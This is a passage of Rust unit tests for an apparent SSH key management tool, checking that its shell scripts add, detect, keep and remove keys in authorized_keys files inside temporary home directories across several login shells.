            assert_eq!(fs::read_to_string(&target).unwrap(), "ssh-rsa AAAA bob\n");
        }

        #[test]
        fn reads_after_a_change_in_any_login_shell() {
            for shell in [
                "sh",
                "/bin/bash",
                "/bin/zsh",
                "/bin/csh",
                "/bin/tcsh",
                "/bin/dash",
            ] {
                if shell.starts_with('/') && !Path::new(shell).exists() {
                    continue;
                }
                let home = tempfile::tempdir().unwrap();
                let read = format!("sh -c '{READ_SCRIPT}'");
                let (ok, printed) = remote(shell, home.path(), &read, "");
                assert!(ok, "{shell}");
                assert_eq!(split_read(&printed), ("", Read::NoFile), "{shell}");

                let add = format!("sh -c '{INSTALL_SCRIPT}'; {read}");
                let (ok, printed) = remote(shell, home.path(), &add, &format!("{KEY} alice"));
                assert!(ok, "{shell}");
                let printed = format!("{printed}\n");
                assert_eq!(
                    split_read(&printed),
                    ("sshkm:added\n", Read::File(&format!("{KEY} alice\n"))),
                    "{shell}"
                );

                let drop = format!("sh -c '{REMOVE_SCRIPT}'; {read}");
                let (ok, printed) = remote(shell, home.path(), &drop, blob());
                assert!(ok, "{shell}");
                let printed = format!("{printed}\n");
                assert_eq!(
                    split_read(&printed),
                    ("sshkm:removed\n", Read::File("")),
                    "{shell}"
                );
            }
        }

        fn mode(path: &Path) -> u32 {
            fs::metadata(path).unwrap().permissions().mode() & 0o777
        }

        #[test]
        fn creates_appends_and_skips_duplicates() {
            let home = tempfile::tempdir().unwrap();
            let file = home.path().join(".ssh/authorized_keys");

            assert_eq!(
                install("sh", home.path(), &format!("{KEY} alice@laptop")),
                (true, "sshkm:added".into())
            );
            assert_eq!(mode(&home.path().join(".ssh")), 0o700);
            assert_eq!(mode(&file), 0o600);
            assert_eq!(
                fs::read_to_string(&file).unwrap(),
                format!("{KEY} alice@laptop\n")
            );

            // The same key with another comment is already there.
            assert_eq!(
                install("sh", home.path(), &format!("{KEY} other comment *")),
                (true, "sshkm:present".into())
            );
            assert_eq!(
                fs::read_to_string(&file).unwrap(),
                format!("{KEY} alice@laptop\n")
            );
        }

        #[test]
        fn a_commented_out_line_with_the_key_is_not_one() {
            let home = tempfile::tempdir().unwrap();
            let dir = home.path().join(".ssh");
            fs::create_dir(&dir).unwrap();
            let file = dir.join("authorized_keys");
            fs::write(&file, format!("# {KEY} lost phone\n  #{KEY}\n")).unwrap();

            assert_eq!(
                install("sh", home.path(), &format!("{KEY} phone")),
                (true, "sshkm:added".into())
            );
            assert_eq!(
                fs::read_to_string(&file).unwrap(),
                format!("# {KEY} lost phone\n  #{KEY}\n{KEY} phone\n")
            );
        }

        #[test]
        fn keeps_existing_lines_and_modes() {
            let home = tempfile::tempdir().unwrap();
            let dir = home.path().join(".ssh");
            fs::create_dir(&dir).unwrap();
            fs::set_permissions(&dir, fs::Permissions::from_mode(0o755)).unwrap();
            let file = dir.join("authorized_keys");
            // An option-prefixed line with a key whose blob contains ours as
            // a prefix, and no final newline.
            let other = format!("from=\"10.0.0.0/8\" {KEY}AAAA bob");
            fs::write(&file, &other).unwrap();
            fs::set_permissions(&file, fs::Permissions::from_mode(0o644)).unwrap();

            assert_eq!(
                install("sh", home.path(), &format!("{KEY} alice")),
                (true, "sshkm:added".into())
            );
            assert_eq!(
                fs::read_to_string(&file).unwrap(),
                format!("{other}\n{KEY} alice\n")
            );
            assert_eq!(mode(&dir), 0o755);
            assert_eq!(mode(&file), 0o644);
        }

        #[test]
        fn passes_through_other_login_shells() {
            for shell in [
                "/bin/bash",
                "/bin/zsh",
                "/bin/csh",
                "/bin/tcsh",
                "/bin/dash",
            ] {
                if !Path::new(shell).exists() {
                    continue;
                }
                let home = tempfile::tempdir().unwrap();
                assert_eq!(
                    install(shell, home.path(), &format!("{KEY} alice")),
                    (true, "sshkm:added".into()),
                    "{shell}"
                );
            }
        }

        #[test]
        fn rejects_garbage() {
            let home = tempfile::tempdir().unwrap();
            assert!(!install("sh", home.path(), "").0);
            assert!(!install("sh", home.path(), "ssh-ed25519").0);
            assert!(!home.path().join(".ssh").exists());
        }
    }
}
